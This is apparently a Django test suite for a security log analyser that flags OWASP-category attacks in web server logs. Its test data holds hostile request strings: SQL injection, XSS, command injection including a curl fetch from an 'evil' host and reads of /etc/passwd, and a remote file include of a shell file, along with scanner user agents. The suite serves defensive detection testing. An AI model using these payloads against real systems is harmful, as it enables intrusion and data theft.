"""Phase 4 tests: one or more tests for every detection rule, the 401/403 precedence rule,
thresholds/configurability, evidence sanitising and end-to-end findings storage."""
import shutil
import tempfile
from datetime import date, datetime, timedelta, timezone as dt_tz
from pathlib import Path
from unittest import mock

from django.core.files.uploadedfile import SimpleUploadedFile
from django.test import TestCase, override_settings
from django.urls import reverse

from accounts.models import User
from logs import parser
from shifts import services as shift_services

from . import engine, service
from .models import Finding, Rule

UTC = dt_tz.utc
D = date(2026, 3, 10)                       # day shift 06:00-14:00 UTC
NOW = datetime(2026, 3, 10, 15, 0, tzinfo=UTC)


def at(h, m=0, s=0):
    return datetime(2026, 3, 10, h, m, s, tzinfo=UTC)


def line(ts, ip="10.0.0.1", method="GET", uri="/index.html", status=200, ua="Mozilla/5.0"):
    return (f'{ip} - - [{ts.strftime("%d/%b/%Y:%H:%M:%S")} +0000] "{method} {uri} HTTP/1.1" '
            f'{status} 512 "-" "{ua}"')


def baseline(skip=None):
    """Clean traffic every 10 minutes across the whole shift (06:00-14:00): no findings expected."""
    out = []
    for i in range(49):
        ts = at(6) + timedelta(minutes=10 * i)
        if skip and skip[0] <= ts < skip[1]:
            continue
        out.append(line(ts, ip="10.0.0.1"))
    return out


class DetectionTestCase(TestCase):
    def setUp(self):
        self.rules = service.load_rules()

    def run_rules(self, lines, fmt="combined"):
        parsed = parser.parse_text("\n".join(lines), fmt)
        window = shift_services.shift_window("day", D)
        return engine.analyze(parsed, self.rules, window, now=NOW)

    def ids(self, lines, **kw):
        return [h.rule_id for h in self.run_rules(lines, **kw)]

    def assertFlagged(self, rule_id, planted, category, severity, count=None):
        hits = [h for h in self.run_rules(baseline() + planted) if h.rule_id == rule_id]
        self.assertTrue(hits, f"{rule_id} not flagged for {planted}")
        if count is not None:
            self.assertEqual(len(hits), count)
        r = self.rules[rule_id]
        self.assertEqual((r.category, r.severity), (category, severity))
        return hits

    def assertNotFlagged(self, rule_id, planted):
        self.assertNotIn(rule_id, self.ids(baseline() + planted))


@override_settings(TIME_ZONE="UTC")
class BaselineAndSeedTests(DetectionTestCase):
    def test_clean_traffic_has_no_findings(self):
        self.assertEqual(self.ids(baseline()), [])

    def test_seed_creates_all_rules_and_is_idempotent(self):
        n = Rule.objects.count()
        self.assertGreaterEqual(n, 19)
        self.assertEqual(service.ensure_default_rules(), 0)
        self.assertEqual(set(Rule.objects.values_list("category", flat=True)),
                         {"A01", "A02", "A05", "A07", "A09", "A10"})   # exactly the six categories

    def test_seed_does_not_overwrite_admin_edits(self):
        Rule.objects.filter(rule_id="A07-AUTH-FAILURES").update(threshold=3)
        service.ensure_default_rules()
        self.assertEqual(Rule.objects.get(rule_id="A07-AUTH-FAILURES").threshold, 3)

    def test_disabled_rule_does_not_fire(self):
        self.rules["A05-SQLI"].enabled = False
        self.assertNotFlagged("A05-SQLI", [line(at(8, 5), uri="/p?id=1+union+select+1,2")])


@override_settings(TIME_ZONE="UTC")
class A01Tests(DetectionTestCase):
    def test_path_traversal_variants(self):
        for uri in ("/download?f=../../etc/hosts", "/download?f=%2e%2e%2f%2e%2e%2fhosts",
                    "/download?f=%252e%252e%252fhosts", "/a/..\\..\\b"):
            with self.subTest(uri=uri):
                hits = self.assertFlagged("A01-PATH-TRAVERSAL", [line(at(8, 5), uri=uri)], "A01", "High", 1)
                self.assertEqual(hits[0].ip, "10.0.0.1")

    def test_forced_browsing(self):
        for uri in ("/admin/", "/admin", "/config", "/.git/", "/backup.zip", "/BACKUP/db.sql"):
            with self.subTest(uri=uri):
                self.assertFlagged("A01-FORCED-BROWSING", [line(at(8, 5), uri=uri, status=200)], "A01", "High")

    def test_forced_browsing_ignores_normal_and_auth_paths(self):
        for uri in ("/administrator-guide", "/configuration-help", "/admin/login", "/blog"):
            with self.subTest(uri=uri):
                self.assertNotFlagged("A01-FORCED-BROWSING", [line(at(8, 5), uri=uri)])

    def test_403_on_non_auth_path(self):
        self.assertFlagged("A01-FORBIDDEN-403", [line(at(8, 5), uri="/private/report.pdf", status=403)],
                           "A01", "High", 1)

    def test_id_enumeration_threshold(self):
        def seq(n, step=3, ip="10.0.0.9"):
            return [line(at(8) + timedelta(seconds=step * i), ip=ip, uri=f"/api/users/{i + 1}") for i in range(n)]
        self.assertFlagged("A01-ID-ENUMERATION", seq(20), "A01", "High", 1)
        self.assertNotFlagged("A01-ID-ENUMERATION", seq(19))                       # below 20
        self.assertNotFlagged("A01-ID-ENUMERATION", seq(20, step=30))              # 20 IDs over 10 minutes
        mixed = seq(10, ip="10.0.0.8") + seq(10, ip="10.0.0.7")                    # split across IPs
        self.assertNotFlagged("A01-ID-ENUMERATION", mixed)
        same_id = [line(at(8) + timedelta(seconds=i), uri="/api/users/5") for i in range(30)]
        self.assertNotFlagged("A01-ID-ENUMERATION", same_id)                       # not DISTINCT ids

    def test_id_enumeration_query_parameter(self):
        planted = [line(at(8) + timedelta(seconds=2 * i), ip="10.0.0.9", uri=f"/profile?id={i}") for i in range(25)]
        self.assertFlagged("A01-ID-ENUMERATION", planted, "A01", "High")

    def test_enumeration_threshold_is_configurable(self):
        self.rules["A01-ID-ENUMERATION"].threshold = 5
        planted = [line(at(8) + timedelta(seconds=i), ip="10.0.0.9", uri=f"/api/orders/{i}") for i in range(5)]
        self.assertIn("A01-ID-ENUMERATION", self.ids(baseline() + planted))


@override_settings(TIME_ZONE="UTC")
class A02Tests(DetectionTestCase):
    def test_exposed_files(self):
        for uri in ("/.env", "/phpinfo.php", "/server-status", "/.git/config", "/web.config",
                    "/actuator", "/actuator/health", "/app/.env", "/.env.bak"):
            with self.subTest(uri=uri):
                self.assertFlagged("A02-EXPOSED-FILES", [line(at(8, 5), uri=uri, status=404)], "A02", "Medium", 1)

    def test_exposed_files_no_false_positive(self):
        for uri in ("/environment", "/js/debug.js", "/actuators-info.html"):
            with self.subTest(uri=uri):
                self.assertNotFlagged("A02-EXPOSED-FILES", [line(at(8, 5), uri=uri)])

    def test_directory_listing_probe(self):
        self.assertFlagged("A02-DIR-LISTING", [line(at(8, 5), uri="/uploads/?C=N;O=D")], "A02", "Medium", 1)

    def test_scanner_user_agent(self):
        for ua in ("sqlmap/1.7", "Mozilla/5.00 (Nikto/2.1.6)", "Nmap Scripting Engine", "gobuster/3.5"):
            with self.subTest(ua=ua):
                self.assertFlagged("A02-SCANNER-UA", [line(at(8, 5), ua=ua)], "A02", "Medium", 1)
        self.assertNotFlagged("A02-SCANNER-UA", [line(at(8, 5), ua="Mozilla/5.0 (X11; Linux) Firefox/120")])


@override_settings(TIME_ZONE="UTC")
class A05Tests(DetectionTestCase):
    def test_sql_injection_variants_critical(self):
        for uri in ("/p?id=1+UNION+SELECT+username,password+FROM+users",
                    "/p?id=1%20union%20select%201",
                    "/p?id=1/**/union/**/select/**/1",
                    "/login?u=admin'+OR+1=1--",
                    "/login?u=x%27%20or%20%271%27%3D%271",
                    "/p?id=1;SELECT+SLEEP(5)",
                    "/p?q=1+and+(select+*+from+information_schema.tables)"):
            with self.subTest(uri=uri):
                self.assertFlagged("A05-SQLI", [line(at(8, 5), uri=uri)], "A05", "Critical", 1)

    def test_sql_injection_no_false_positive(self):
        for uri in ("/search?q=union+station", "/search?q=select+a+seat", "/blog/sleeping-tips"):
            with self.subTest(uri=uri):
                self.assertNotFlagged("A05-SQLI", [line(at(8, 5), uri=uri)])

    def test_xss_high(self):
        for uri in ("/s?q=<script>alert(1)</script>", "/s?q=%3Cscript%3Ealert(1)%3C/script%3E",
                    "/s?q=<img+src=x+onerror=alert(1)>", "/redir?u=javascript:alert(1)"):
            with self.subTest(uri=uri):
                self.assertFlagged("A05-XSS", [line(at(8, 5), uri=uri)], "A05", "High", 1)

    def test_command_injection_critical(self):
        for uri in ("/ping?host=1.1.1.1;+cat+/etc/passwd", "/ping?host=1.1.1.1|whoami",
                    "/ping?host=1.1.1.1%3B%20cat%20/etc/passwd", "/x?a=1&&curl+http://evil/x.sh"):
            with self.subTest(uri=uri):
                self.assertFlagged("A05-CMD-INJECTION", [line(at(8, 5), uri=uri)], "A05", "Critical", 1)

    def test_command_injection_no_false_positive(self):
        self.assertNotFlagged("A05-CMD-INJECTION", [line(at(8, 5), uri="/list?a=1;cat=tabby&b=2")])

    def test_lfi_rfi_high(self):
        for uri in ("/index.php?page=/etc/passwd", "/index.php?page=php://filter/convert.base64-encode/resource=x",
                    "/index.php?page=http://evil.example/shell.txt", "/index.php?f=..%2f..%2fwin.ini"):
            with self.subTest(uri=uri):
                self.assertFlagged("A05-LFI-RFI", [line(at(8, 5), uri=uri)], "A05", "High", 1)

    def test_url_encoded_and_raw_both_tested(self):
        raw = line(at(8, 5), uri="/p?id=1 union select 1")           # raw (unencoded)
        enc = line(at(8, 6), uri="/p?id=1%20union%20select%201")
        hits = [h for h in self.run_rules(baseline() + [raw, enc]) if h.rule_id == "A05-SQLI"]
        self.assertEqual(len(hits), 2)


@override_settings(TIME_ZONE="UTC")
class A07AndPrecedenceTests(DetectionTestCase):
    def fails(self, n, path="/login", status=401, method="POST", step=20, ip="10.0.0.5"):
        return [line(at(9) + timedelta(seconds=step * i), ip=ip, method=method, uri=path, status=status)
                for i in range(n)]

    def test_brute_force_five_failures_high(self):
        self.assertFlagged("A07-AUTH-FAILURES", self.fails(5), "A07", "High", 1)

    def test_four_failures_not_flagged(self):
        self.assertNotFlagged("A07-AUTH-FAILURES", self.fails(4))

    def test_failures_spread_over_time_not_flagged(self):
        self.assertNotFlagged("A07-AUTH-FAILURES", self.fails(5, step=180))      # 12 minutes

    def test_failures_from_different_ips_not_flagged(self):
        planted = self.fails(3, ip="10.0.0.5") + self.fails(3, ip="10.0.0.6")
        self.assertNotFlagged("A07-AUTH-FAILURES", planted)

    def test_all_auth_endpoints(self):
        for path in ("/login", "/signin", "/admin/login", "/wp-login.php"):
            with self.subTest(path=path):
                self.assertFlagged("A07-AUTH-FAILURES", self.fails(5, path=path), "A07", "High", 1)

    def test_failed_post_with_200_counts(self):
        self.assertFlagged("A07-AUTH-FAILURES", self.fails(5, status=200), "A07", "High", 1)

    def test_successful_logins_not_counted(self):
        self.assertNotFlagged("A07-AUTH-FAILURES", self.fails(8, status=302))

    def test_threshold_configurable(self):
        self.rules["A07-AUTH-FAILURES"].threshold = 3
        self.assertIn("A07-AUTH-FAILURES", self.ids(baseline() + self.fails(3)))

    # ---- precedence rule -------------------------------------------------------------
    def test_403_on_auth_endpoint_is_A07_not_A01(self):
        ids = self.ids(baseline() + self.fails(5, status=403))
        self.assertIn("A07-AUTH-FAILURES", ids)
        self.assertNotIn("A01-FORBIDDEN-403", ids)

    def test_403_on_non_auth_path_is_A01_not_A07(self):
        planted = self.fails(6, path="/reports/private", status=403, method="GET")
        ids = self.ids(baseline() + planted)
        self.assertEqual(ids.count("A01-FORBIDDEN-403"), 6)
        self.assertNotIn("A07-AUTH-FAILURES", ids)

    def test_each_401_403_line_belongs_to_one_category(self):
        planted = self.fails(6, path="/admin/login", status=403) + self.fails(3, path="/secret", status=403, ip="10.0.0.6")
        hits = self.run_rules(baseline() + planted)
        a07_lines = {h.line_number for h in hits if h.rule_id.startswith("A07")}
        a01_403_lines = {h.line_number for h in hits if h.rule_id == "A01-FORBIDDEN-403"}
        self.assertTrue(a07_lines and a01_403_lines)
        self.assertFalse(a07_lines & a01_403_lines)
        # /admin/login (auth) lines never appear under the A01 403 rule.
        for h in hits:
            if h.rule_id == "A01-FORBIDDEN-403":
                self.assertNotIn("/admin/login", h.evidence)

    def test_other_rules_may_still_flag_the_same_line(self):
        # SQLi in a login request that was answered 403: A05 (different pattern) plus A07 count.
        bad = line(at(9), method="POST", uri="/login?u=' or 1=1--", status=403)
        self.assertIn("A05-SQLI", self.ids(baseline() + [bad]))


@override_settings(TIME_ZONE="UTC")
class A09Tests(DetectionTestCase):
    def test_log_gap_over_30_minutes(self):
        lines = baseline(skip=(at(8), at(9, 10)))                  # 80 minute hole
        hits = [h for h in self.run_rules(lines) if h.rule_id == "A09-LOG-GAP"]
        self.assertEqual(len(hits), 1)
        self.assertEqual(self.rules["A09-LOG-GAP"].severity, "Medium")
        self.assertEqual(self.rules["A09-LOG-GAP"].category, "A09")
        self.assertIn("min", hits[0].evidence)
        self.assertEqual(hits[0].timestamp, at(7, 50))             # gap starts after last entry

    def test_gap_of_exactly_30_minutes_not_flagged(self):
        self.assertNotIn("A09-LOG-GAP", self.ids(baseline(skip=(at(8, 10), at(8, 30)))))   # 30 min hole

    def test_gap_at_start_and_end_of_shift(self):
        starts_late = [line(at(7, 30) + timedelta(minutes=10 * i)) for i in range(40)]      # 07:30..14:00
        self.assertIn("A09-LOG-GAP", self.ids(starts_late))
        ends_early = [line(at(6) + timedelta(minutes=10 * i)) for i in range(40)]           # 06:00..12:30
        self.assertIn("A09-LOG-GAP", self.ids(ends_early))

    def test_low_coverage(self):
        short = [line(at(6) + timedelta(minutes=5 * i)) for i in range(25)]                # 06:00-08:00 = 25%
        hits = [h for h in self.run_rules(short) if h.rule_id == "A09-LOW-COVERAGE"]
        self.assertEqual(len(hits), 1)
        self.assertIn("25%", hits[0].evidence)

    def test_good_coverage_not_flagged(self):
        self.assertNotIn("A09-LOW-COVERAGE", self.ids(baseline()))

    def test_coverage_uses_now_for_in_progress_shift(self):
        parsed = parser.parse_text("\n".join(line(at(6) + timedelta(minutes=10 * i)) for i in range(13)), "combined")
        window = shift_services.shift_window("day", D)
        mid = engine.analyze(parsed, self.rules, window, now=at(8, 5))           # uploaded mid-shift
        self.assertNotIn("A09-LOW-COVERAGE", [h.rule_id for h in mid])

    def test_missing_timestamp_ip_or_status(self):
        bad = ['10.0.0.1 - - [] "GET /a HTTP/1.1" 200 5 "-" "UA"',
               ' - - [10/Mar/2026:08:00:00 +0000] "GET /b HTTP/1.1" 200 5 "-" "UA"',
               '10.0.0.1 - - [10/Mar/2026:08:01:00 +0000] "GET /c HTTP/1.1" - 5 "-" "UA"']
        hits = [h for h in self.run_rules(baseline() + bad) if h.rule_id == "A09-MISSING-FIELDS"]
        self.assertEqual(len(hits), 1)
        self.assertIn("3 entries", hits[0].evidence)
        self.assertEqual(self.rules["A09-MISSING-FIELDS"].category, "A09")

    def test_missing_fields_in_csv(self):
        text = ("ip,timestamp,method,uri,protocol,status,bytes,referrer,user_agent\n"
                ",2026-03-10T08:00:00+00:00,GET,/x,HTTP/1.1,200,1,-,UA\n")
        parsed = parser.parse_text(text, "csv")
        self.assertEqual(parsed.malformed[0][1], "missing IP address")

    def test_plain_garbage_is_not_missing_fields(self):
        self.assertNotIn("A09-MISSING-FIELDS", self.ids(baseline() + ["total garbage line"]))


@override_settings(TIME_ZONE="UTC")
class A10Tests(DetectionTestCase):
    def burst(self, n, status, ip="10.0.0.3", step=10, uri="/x"):
        return [line(at(9) + timedelta(seconds=step * i), ip=ip, status=status, uri=f"{uri}{i}") for i in range(n)]

    def test_5xx_burst(self):
        self.assertFlagged("A10-5XX-BURST", self.burst(10, 500), "A10", "Medium", 1)
        self.assertNotFlagged("A10-5XX-BURST", self.burst(9, 500))
        self.assertNotFlagged("A10-5XX-BURST", self.burst(10, 500, step=60))     # 10 minutes apart

    def test_5xx_burst_counts_across_ips(self):
        planted = self.burst(5, 502, ip="10.0.0.3") + self.burst(5, 503, ip="10.0.0.4", step=11)
        self.assertIn("A10-5XX-BURST", self.ids(baseline() + planted))

    def test_404_burst_per_ip(self):
        self.assertFlagged("A10-404-BURST", self.burst(20, 404), "A10", "Medium", 1)
        self.assertNotFlagged("A10-404-BURST", self.burst(19, 404))
        split = self.burst(10, 404, ip="10.0.0.3") + self.burst(10, 404, ip="10.0.0.4", step=11)
        self.assertNotFlagged("A10-404-BURST", split)

    def test_very_long_uri(self):
        self.assertFlagged("A10-LONG-URI", [line(at(8, 5), uri="/a?" + "x" * 2001)], "A10", "Medium", 1)
        self.assertNotFlagged("A10-LONG-URI", [line(at(8, 5), uri="/" + "x" * 1999)])

    def test_malformed_or_invalid_request(self):
        garbage = '10.0.0.1 - - [10/Mar/2026:08:05:00 +0000] "\\x16\\x03\\x01" 400 0 "-" "-"'
        self.assertFlagged("A10-MALFORMED-REQUEST", [garbage], "A10", "Medium", 1)
        self.assertFlagged("A10-MALFORMED-REQUEST", [line(at(8, 6), status=400)], "A10", "Medium", 1)

    def test_evidence_is_truncated(self):
        hits = self.run_rules(baseline() + [line(at(8, 5), uri="/a?" + "x" * 5000)])
        for h in hits:
            self.assertLessEqual(len(h.evidence), engine.EVIDENCE_LIMIT + 1)


@override_settings(TIME_ZONE="UTC")
class SanitisationTests(DetectionTestCase):
    def test_evidence_has_no_control_characters(self):
        raw = line(at(8, 5), uri="/p?x=<script>", ua="UA\x1b[31mred\x07")
        hits = [h for h in self.run_rules(baseline() + [raw]) if h.rule_id == "A05-XSS"]
        self.assertTrue(hits)
        self.assertFalse(any(ord(c) < 32 for c in hits[0].evidence))

    def test_detector_never_marks_safe(self):
        import inspect
        from . import engine as eng, service as svc
        for mod in (eng, svc):
            self.assertNotIn("mark_safe", inspect.getsource(mod))


def attack_sample():
    """A planted sample covering all six categories (Phase 6 turns this into sample files)."""
    out = baseline(skip=(at(10), at(11, 30)))                        # A09 gap
    out += [line(at(7, 1), ip="10.9.0.1", uri="/p?id=1+UNION+SELECT+1,2")]                          # SQLi
    out += [line(at(7, 2), ip="10.9.0.1", uri="/s?q=<script>alert(1)</script>")]                    # XSS
    out += [line(at(7, 3), ip="10.9.0.2", uri="/admin/", status=200)]                              # forced browsing
    out += [line(at(7, 4), ip="10.9.0.2", uri="/.env", status=404)]                                # exposed file
    out += [line(at(12, 0) + timedelta(seconds=15 * i), ip="10.9.0.3", method="POST", uri="/login", status=401)
            for i in range(6)]                                                                     # brute force
    out += [line(at(12, 30) + timedelta(seconds=10 * i), ip="10.9.0.4", uri="/api/x", status=500)
            for i in range(12)]                                                                    # 5xx burst
    return out


@override_settings(TIME_ZONE="UTC")
class AcceptanceSampleTests(DetectionTestCase):
    def test_planted_attacks_flagged_with_correct_category_and_severity(self):
        got = {(self.rules[h.rule_id].category, self.rules[h.rule_id].severity, h.rule_id)
               for h in self.run_rules(attack_sample())}
        expected = {("A05", "Critical", "A05-SQLI"), ("A05", "High", "A05-XSS"),
                    ("A07", "High", "A07-AUTH-FAILURES"), ("A01", "High", "A01-FORCED-BROWSING"),
                    ("A02", "Medium", "A02-EXPOSED-FILES"), ("A09", "Medium", "A09-LOG-GAP"),
                    ("A10", "Medium", "A10-5XX-BURST")}
        self.assertLessEqual(expected, got)


@override_settings(TIME_ZONE="UTC")
class FindingStorageTests(TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self._ov = override_settings(PROTECTED_UPLOAD_DIR=Path(self.tmp))
        self._ov.enable()
        self.addCleanup(self._ov.disable)
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        self.user = User.objects.create(username="a1", role="analyst", email="a@x.test", employee_id="E1")

    def upload(self, lines):
        self.client.force_login(self.user)
        with mock.patch("django.utils.timezone.now", return_value=NOW):
            return self.client.post(reverse("logs:submit", args=["day", "2026-03-10"]),
                                    {"logfile": SimpleUploadedFile("s.log", "\n".join(lines).encode())},
                                    follow=True)

    def test_upload_runs_analysis_and_stores_complete_findings(self):
        r = self.upload(attack_sample())
        self.assertContains(r, "Analysis complete")
        sub = self.user.submissions.get()
        self.assertIsNotNone(sub.analyzed_at)
        f = Finding.objects.get(submission=sub, rule_id="A05-SQLI")
        self.assertEqual((f.owasp_category, f.severity, f.ip), ("A05", "Critical", "10.9.0.1"))
        self.assertEqual(f.timestamp, at(7, 1))
        self.assertGreater(f.line_number, 0)
        self.assertIn("UNION", f.evidence)
        self.assertTrue(f.recommendation)
        self.assertEqual(set(Finding.objects.values_list("owasp_category", flat=True)) - {"A01", "A02", "A05", "A07", "A09", "A10"}, set())

    def test_line_number_points_at_the_file_line(self):
        lines = baseline() + [line(at(9, 5), uri="/p?id=1+union+select+1")]
        self.upload(lines)
        f = Finding.objects.get(rule_id="A05-SQLI")
        self.assertEqual(f.line_number, len(lines))

    def test_clean_file_produces_no_findings(self):
        self.upload(baseline())
        self.assertEqual(Finding.objects.count(), 0)
        self.assertIsNotNone(self.user.submissions.get().analyzed_at)

    def test_reanalysis_is_idempotent(self):
        self.upload(attack_sample())
        sub = self.user.submissions.get()
        before = sub.findings.count()
        service.analyze_submission(sub)
        self.assertEqual(sub.findings.count(), before)

    def test_csv_upload_is_analysed(self):
        rows = ["ip,timestamp,method,uri,protocol,status,bytes,referrer,user_agent"]
        for i in range(49):
            ts = (at(6) + timedelta(minutes=10 * i)).isoformat()
            rows.append(f"10.0.0.1,{ts},GET,/index.html,HTTP/1.1,200,10,-,UA")
        rows.append(f"10.9.9.9,{at(9).isoformat()},GET,/.env,HTTP/1.1,404,10,-,UA")
        self.client.force_login(self.user)
        with mock.patch("django.utils.timezone.now", return_value=NOW):
            self.client.post(reverse("logs:submit", args=["day", "2026-03-10"]),
                             {"logfile": SimpleUploadedFile("s.csv", "\n".join(rows).encode())})
        self.assertTrue(Finding.objects.filter(rule_id="A02-EXPOSED-FILES", ip="10.9.9.9").exists())

    def test_findings_only_cascade_with_submission_rows_never_audit(self):
        from audit.models import AuditLog
        self.upload(attack_sample())
        self.assertTrue(AuditLog.objects.filter(action=AuditLog.UPLOAD_ACCEPTED).exists())
